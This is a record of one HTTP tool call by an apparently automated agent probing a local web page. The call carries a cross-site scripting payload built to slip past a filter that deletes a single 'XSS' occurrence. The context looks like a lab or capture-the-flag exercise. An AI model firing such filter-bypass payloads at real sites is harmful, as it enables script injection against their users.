# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if XXSSSS becomes XSS after filter removes one XSS occurrence","directly_call_identifier":"test_double_nesting_xss_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\"\u003e\u003csvg/onload=alert('XXSSSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32823/page"}}
```

